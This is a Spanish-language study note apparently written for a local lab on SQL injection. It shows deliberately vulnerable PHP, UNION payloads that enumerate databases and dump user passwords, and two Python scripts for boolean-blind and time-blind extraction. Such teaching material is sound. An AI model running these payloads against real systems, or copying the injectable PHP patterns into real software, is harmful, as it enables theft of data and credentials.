---
tags:
  - "#sql"
  - web
  - "#php"
  - "#sqli"
  - "#owasp"
---
>Para poder hacer todos los laboratorios estaremos montando todo en local para que podamos ver de que trata todo 

	service mysql start
	service apache2 start
> una inyección SQL consiste en lograr mete código SQL por un campo o un formulario pudiendo alterar el contenido de la consulta a la base de datos que tiene que se SQL 

> cuando realizamos una consulta a la base de datos que sea SQL queremos representar esos datos en la pagina como puede ser *productos de gatos * o *productos de xx precio* todo hace que se tramite una **QUERY** [^1] y partir de lo que nos represente podemos sacar información o también puede llegar a hacer con códigos de estado [^2]

---
# Bases

> la estructura de las bases de datos de SQL siguen el siguiente orden


![[Pasted image 20240122193856.png]]

> para un servidor de bases de datos, pueden haber varias Bases de Datos 
> -  en las Bases de datos hay tablas
> -  en las tablas hay columnas
> - los datos están en las columnas

> digamos que tu quieres ver por todos los usuarios que tiene la suscripción paga
> pues para esto debes de decir en 
> 
> - la base de datos actual 'WIL' quiero ver los usuarios, suscripción  de la tablas Users

 ```sql
  select user,suscipcion from Users
 ```

![[Pasted image 20240122195330.png]]


> si quiero ver si el usuario pedro esta activo 

```sql
SELECT user,suscipcion FROM Users WHERE user = 'pedro';
```

![[Pasted image 20240122221541.png]]

> pero y que tiene que ver todo esto pues hagamos de cuenta que donde dice  ` user = 'pedro ' `  cambiamos a `pedro` y metemos lo que queramos, tengamos en cuanta que  `pedro` lo ingresa el usuario entonces como este dato lo ingresa el usuario (web) puede que tenga caracteres que alteren la QUERY  

> que pasaría si le ponemos una comilla simple a pedro pues se tensaría la cosa no? bueno eso es un SQLI [^3] como dijo S4vitar *'mucha teoría vamos a la practica'*


## Comando importantes (en consola interactiva)

|Comando | Descripción |
|---|-|
| ``show databases/tables `` | mostrara las bases de datos/tablas | 
| ``use NOMBRE_BASE``  | se usara la base de datos   |
| ``describe NOMBRE_TABLA `` | mostrara las columnas de la tabla | 

---
# Configuración Local

> para el entorno de prueba vamos a crear una base de datos con MySQL y vamos a crear un servidor web para poder interactuar con la base de datos a partir de PHP 

instalar todo lo que vamos a usar 

``` bash
apt install mariadb-server apache2 php-mysql
```

## Seguridad básica  

> vamos a crear el archivo PHP que se conecte con la base de datos 

``` php
<?php
    $Server =  "localhost";
    $username = "WIL";
    $password =  "Sebas11411";
    $database = "WIL";

    $conn = new mysqli($Server,$username,$password,$database);
    $id= $_GET['id'];
    $data= mysqli_query($conn , "select name_user,password from Users where id = '$id'");
    $response = mysqli_fetch_array($data);
    echo $response['name_user'];
?>
```

> configuración de MySQL

``` bash
mysql -uroot -p
```

> creando la base de datos 

``` sql
create database WIL
use database WIL
create table Users(id int(32), name_user varchar(32), password varchar(32));
insert into Users(id,name_user,password) values (1,david,melapelas);
insert into Users(id,name_user,password) values (2,'sebas','jajajmela_pelas_en_revesa');
insert into Users(id,name_user,password) values (3,'bonnie','pero_que_es_esto_revesa');

create user 'WIL'@'localhost' identified by 'Sebas11411';
grant all privileges on WIL.* to 'WIL'@'localhost';
```


> vamos a ver que pasa cuando le damos a el identificador numero 1 en la url

![[Pasted image 20240123135456.png]]

> Pero vemos que si le damos una comilla se daña y no muestra nada 

![[Pasted image 20240123135541.png]]

> vemos que  estamos alterando la QUERY que vimos hace un rato 

> si la haces un comentario al final vas dar mas funcionalidad a este error  por que la comilla que esta libre va quedar comentada 

```sql
Select name_user,password from Users where id = '1'-- -';
```

![[Pasted image 20240123135718.png]]

> tratemos de listar la base de datos actualmente en uso 
> para esto vamos usar el `union select 1,2,3, ... `  y vamos ver como lo podemos hacer 
> 

![[Pasted image 20240123135908.png]]

> porque 1,2 ? por que sabemos que por detras la QUERY esta seleccionado dos campos el usuario y la contraseña pero si no supiéramos podemos hacer a partir de fuzz 

> pero seguimos sin poder hace nada por que vemos todo igual pero vamos a ver que base de datos esta en uso y que usuario lo esta haciendo 

### ver nombre de la base de datos

> cambiamos el identificador para que lo encuentre y nos represente la siguiente dato que va a ser el nombre de la base por que pusimos
> 
``` sql
database()
```
		NOTA: ESTA BASE DE DATOS ES LA QUE ESTA EN USO 

![[Pasted image 20240123140131.png]]

> Para poder ver todas las bases de datos que hay en el servidor o al que se pueden acceder lo haríamos de la siguiente manera 

> esta se va a componer de dos partes  `group_concat()` y el ` schema_name ` , ` from information_schema.schemata` 

> el `group_concat() `es para que me muestre todos los datos en una sola linea   

>  `schema_name` es la manera de decir que quiero ver los nombre de las bases de datos 

> `information_schema.schemata` es para decir que de hay quiero ver la información 

![[Pasted image 20240123140645.png]]
### ver tablas existentes en la base de datos 

> a partir del mismo principio vamos a representar los datos en la pantalla a partir del ` group_concat()` para ver todas las tablas que hay si es que hay mas de una 

```  sql
union select group_concat(table_name),2 from information_schema.tables where table_schema='WIL' -- -
```

> lo que va a cambiar es que vamos a decir que

> `table_schema='WIL'` es para decir que esa es la base de datos a seleccionar 

> `information_schema.tables `  es pa decir que quiero ver las tablas

 
![[Pasted image 20240123141442.png]]


>hagamos un resumen de lo que sabes a partir de lo que hemos podido sacar de la SQLI 


![[Pasted image 20240123142129.png]]

### vamos a ver que columns tiene tabla


> esto lo aremos cambiando los valores que ya sabemos 

``` sql
select group_concat(column_name),2 from information_schema.columns where table_schema='WIL' and table_name='Users' -- -
```

> que cambio ?

> `column_name ` para poder ver lo 
> `information_schema.columns `  para decir que quiero ver las columnas 
> `where table_schema='WIL' ` para ver las bases de datos que se llama WIL 
> `and table_name='Users'` y que solo sean de la tabla de `Users`


![[Pasted image 20240123142300.png]]

![[Pasted image 20240123142554.png]]


### ver los datos 

> ahora podemos sacar los datos por que conocemos toda la ruta de la base de datos tabla columnas 

```sql
	select group_concat(id,' - ',name_user,0x3a,password),2 from Users-- -
```

![[Pasted image 20240123143139.png]]

> uy pero que paso con todos los `schema` y todo eso ya no los necesitamos por que estamos usando la base de datos que se llama WIL entonces como ya esta en uso pues no es necesario pero digamos que queremos ver los datos que tiene otra base de datos que esta hay misma pues la aremos de la siguiente manera

``` sql
	select group_concat(id,' - ',name,0x3a,preice),2 from SHOP.Products-- -
```

![[Pasted image 20240123144635.png]]

> que cambia ? solo que antes de la tablas vas a indicar la base de datos 

---

## media (corrección de caracteres)

> hay veces en las que el desarrollador de la pagina web lo hace maso entonces hace que no se puedan meter `'` entonces hace que se joda un poco la inyección

> a patir de codigo de php de [base](#básica)  solo cambiaremos unas pequeñas cosas para __*'segurisar'*__


``` php
<?php
    $Server =  "localhost";
    $username = "WIL";
    $password =  "Sebas11411";
    $database = "WIL";

    $conn = new mysqli($Server,$username,$password,$database);
    
    // Tipo de seguriad evita que puedas poner comillas, esto ayuda a evitar el uso de enumeracion de tablas y columnas mas no de la base de datos   
    $id = mysqli_real_escape_string($conn,$_GET['id']);
    
    $data= mysqli_query($conn , "select name_user,password from Users where id = $id");
    $response = mysqli_fetch_array($data);

    if (! isset($response['name_user'])){
      http_response_code(404);
    }
?>
```


>veremos de la siguiente manera si tratamos de saltarnos la la QUERY como lo hacíamos antes  

> no se pueden sacar las columns y tampoco las tablas solo las bases de datos por que al no poder seleccionarlas no se puede hacer eso de ellas 

> cuando la QUERY ES CORRECTA podemos ver un código de estado diferente al que cuando es incorrecto


![[Pasted image 20240124085011.png]]

![[Pasted image 20240124085040.png]]


> cuando la QUERY esta bien vemos un codigo de estado 200 y cuando no lo es vemos un estado 404 

> lo aremos a partir de una comparación de el un carácter contra otro a partir de ataque de fuerza bruta 

``` python

import requests #para poder hacer peticiones a un servidor que en este caso es el de que esta montado en php
import signal #  poder para la ejecion de manera seguira con el CTR+C 
import sys # poder terminar la ejecucion de codigo 
import time # tiempos 
import string # poder scar todas las teclas posible que hay osea a,b,c,d,e,f,g,h,i,j,k,l,m,ñ,op,q,r,s,t,u,v,w,x,y,z
from pwn import * #barras de progreso 

# Ctrl+c
def def_handler(sig, frame):
    print('saliendo ...')
    sys.exit(1)

# Ctrl+c
signal.signal(signal.SIGINT, def_handler)

# varibales
main_url = 'http://192.168.1.15/SQLI_MEDIA.php'
charhars = string.printable
print(charhars)

# se fine la funcion del ataque 
def makeSQL():
    p1 =  log.progress("Fuerza SQLI") # barra de progreso 1 
    p1.status("Inciando ATAQUEE ") # estado de la barra de progreso 
    time.sleep(2) # espera de 2 segundos para poder ver las barra de progreso 1 
    p2 = log.progress('datos recolectos:') # barra de progreso 2
    data = '' 
    for i in range(1,150):# iterar entre las posiciones de la palabra 
        for chart in range(33,126): # debio al estado de hex son la posiciones que puede tomar 
            sqli_url = main_url + "?id=99999 or (select(select ascii(substring(group_concat(password,name_user),%d,1)) from Users )=%d) -- -" % (i,chart)
            r = requests.get(sqli_url) # mandar peticion
            if r.status_code == 200:
                data = data + chr(chart)
                p2.status(data)
                break
    sys.exit(0)

# incio del la ejecucion del programa 
if __name__ == '__main__':
  
    makeSQL()

```

> lo que debemos de saber es la columns, tablas

> esto hace que compre una posición de carácter de una palabra contra un numero ASCII 

![[Pasted image 20240124090849.png]]


> dado el caso de que no sepamos las columns y las tablas podemos hacer una ataque de diccionario con espectro a las las columnas y tablas recordemos que siempre van a tener que ver con password o passw o algo por el estilo 



## time 

> si probamos con todo pero no no dale nada ni en la pantalla no errores vamos a hacer con el tiempo de respuesta del servidor

> es lo mismo que antes solo que en ves que veamos un código de estado vamos a hacer comparación de tiempos 

```python

import requests
import signal 
import sys
import time
import string
from pwn import *

# Ctrl+c
def def_handler(sig, frame):
    print('saliendo ...')
    sys.exit(1)


# Ctrl+c
signal.signal(signal.SIGINT, def_handler)



# varibales 

main_url = 'http://192.168.1.15/SQLI_MEDIA.php'
charhars = string.printable

def makeSQL():

    p1 = log.progress("Fuerza SQLI")
    p1.status("Inciando ATAQUEE ")
    time.sleep(2)
    p2 = log.progress('datos recolectos:')
    data = ''
    time_e = 0.25
    for i in range(1,150):
        
        for chart in range(33,126):
            sqli_url = main_url + f"?id=1 and if(ascii(substr(database(),%d,1))=%d, sleep({time_e}),1)  -- -" % (i,chart)
            time_init =  time.time()
            r = requests.get(sqli_url)
            time_fish =  time.time()
            if time_fish - time_init >= time_e: 
                data = data +  chr(chart)
                p2.status(data)
                break
    sys.exit(0)
if __name__ == '__main__':
    makeSQL()

```


# PortSwigger

>vamos a tener una nos laboratorios que vamos a poder probar en SQLI 



[[pendientes]]
link 
[LAB PortSwigger](https://portswigger.net/web-security/sql-injection)

---
# Resuemen

## basicas 

> son las mas fáciles de hacer puesto que podemos ver no tenemos restricción con respecto a lo que metemos  como input por que podemos meter comillas podemos meter varias sentencias lo uno que puede llegar a ser diferente es que tenemos que usar el ` gropu-concat()` para poder ver el contenido en una sola linea 
> es fácil de cierto modo


## media

> se puede ver que la mejor sanitización es evitar  ` ' ` por que vemos que hace sea mas complicado por el tema de seleccionar las tablas y las columns esto hace qu sea tan complicado sacar toda la información a pesar de eso de todas maneras estamos viendo que se no es segura por que podemos ver las bases de datos y se se hace un ataque de diccionario con respecto a los nombres las tablas y columnas 

> el [[Python ofensivo]] y el [[BurpSuite]] son cosas que si o si se tiene que saber usar y mas cuando es a ciegas por que todo se acontece a partir de condiciones que son especificas entonces toca todo con script de *Python* o incluso de *bash*  

----
# Referencias 

[^1]: me hago referencia a un ``select t * from ... ``
[^2]: El código de estado de la respuesta de la cabecera  esto se ve mas adelante 
[^3]: SQL inyección


---

# sqlite 


RESULTA QUE EXISTEN UNAS MANERAS DE PODER BYPASEAR VARIOS TIPOS DE RESTRICIONES QUE PUEDEN LLEGAR A TENER LOS MOTORES DE SE SQLITE Y ES 
 ' GLOB '*
 
 
